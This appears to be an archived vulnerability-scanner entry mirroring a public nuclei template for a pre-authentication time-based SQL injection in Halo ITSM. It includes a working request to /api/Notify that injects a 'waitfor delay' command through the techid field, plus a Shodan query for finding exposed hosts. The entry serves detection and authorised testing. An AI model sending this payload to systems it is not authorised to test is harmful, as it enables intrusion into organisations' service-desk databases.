---
title: 'halo-tism-sqli: Halo ITSM - Pre-Authentication SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Halo ITSM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/halo-tism-sqli.yaml
biupoc_url: https://poc.biu.life/ti/PRp5N6FoS1GQF_K3ExxeNglBI46FteoL8eJe-9DCEYymRpXzdRU3k5kIiHcPCuTsLkE198qG5wpUm58C6OArR1ucvgcpyZWViktujM-RkOg
references:
- https://slcyber.io/research-center/loose-types-sink-ships-pre-authentication-sql-injection-in-halo-itsm/
- https://slcyber.io/press/assetnote-identifies-critical-pre-auth-sql-injection-vulnerability-in-halo-itsm/
- https://usehalo.com/security/security-response-report-sql-injection-vulnerability/
- https://www.securityweek.com/halo-itsm-vulnerability-exposed-organizations-to-remote-hacking/
- https://gbhackers.com/halo-itsm-vulnerability/
- https://www.xitx.com/critical-sql-injection-vulnerability-in-halo-itsm/
- https://beyondmachines.net/event_details/critical-pre-authentication-sql-injection-vulnerability-reported-in-halo-itsm-s-r-h-p-7
- https://www.reddit.com/r/netsec/comments/1jpnxxz/loose_types_sink_ships_preauthentication_sql/
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/14224170532
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=35061
---

# halo-tism-sqli: Halo ITSM - Pre-Authentication SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PRp5N6FoS1GQF_K3ExxeNglBI46FteoL8eJe-9DCEYymRpXzdRU3k5kIiHcPCuTsLkE198qG5wpUm58C6OArR1ucvgcpyZWViktujM-RkOg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Halo ITSM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Time-Based SQL Injection vulnerability in Halo ITSM allows unauthenticated attackers to execute malicious SQL queries by leveraging time delays, potentially leading to data exfiltration, privilege escalation, or full system compromise.

## PoC

```yaml
id: halo-tism-sqli

info:
  name: Halo ITSM - Pre-Authentication SQL Injection
  author: rootxharsh,iamnoooob,pdresearch
  severity: critical
  description: |
    A Time-Based SQL Injection vulnerability in Halo ITSM allows unauthenticated attackers to execute malicious SQL queries by leveraging time delays, potentially leading to data exfiltration, privilege escalation, or full system compromise.
  reference:
    - https://slcyber.io/assetnote-security-research-center/loose-types-sink-ships-pre-authentication-sql-injection-in-halo-itsm/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:489905671
  tags: halo,itsm,sqli,time-based-sqli,vuln

variables:
  string: "{{rand_text_numeric(10)}}"

http:
  - raw:
      - |
        @timeout: 20s
        POST /api/Notify HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
          "sessionid": "{{randstr}}",
          "tracking0": "{{string}}",
          "techid": "1;waitfor delay '0:0:6'--",
          "pickuptime": "2025-03-03T10:00:00",
          "lastactiontime": "2025-03-03T10:00:00",
          "chatlog": "{{randstr}}"
        }

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains(body, "ok")'
        condition: and
# digest: 490a0046304402204c482b0e133ea41cfc0d718c3b1658df2db2ffa25cc56dc61dae57f23d0b147b02201a97058ab98129bbd55438d69258b52e82910ec8bb37f9fe91f1567ddf1a90ba:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_halo-tism-sqli-halo-itsm-pre-authentication-sql-injection.yaml`](../../pocs/2025/2025_halo-tism-sqli-halo-itsm-pre-authentication-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/halo-tism-sqli.yaml
- https://slcyber.io/research-center/loose-types-sink-ships-pre-authentication-sql-injection-in-halo-itsm/
- https://slcyber.io/press/assetnote-identifies-critical-pre-auth-sql-injection-vulnerability-in-halo-itsm/
- https://usehalo.com/security/security-response-report-sql-injection-vulnerability/
- https://www.securityweek.com/halo-itsm-vulnerability-exposed-organizations-to-remote-hacking/
- https://gbhackers.com/halo-itsm-vulnerability/
- https://www.xitx.com/critical-sql-injection-vulnerability-in-halo-itsm/
- https://beyondmachines.net/event_details/critical-pre-authentication-sql-injection-vulnerability-reported-in-halo-itsm-s-r-h-p-7
- https://www.reddit.com/r/netsec/comments/1jpnxxz/loose_types_sink_ships_preauthentication_sql/
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/14224170532
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=35061
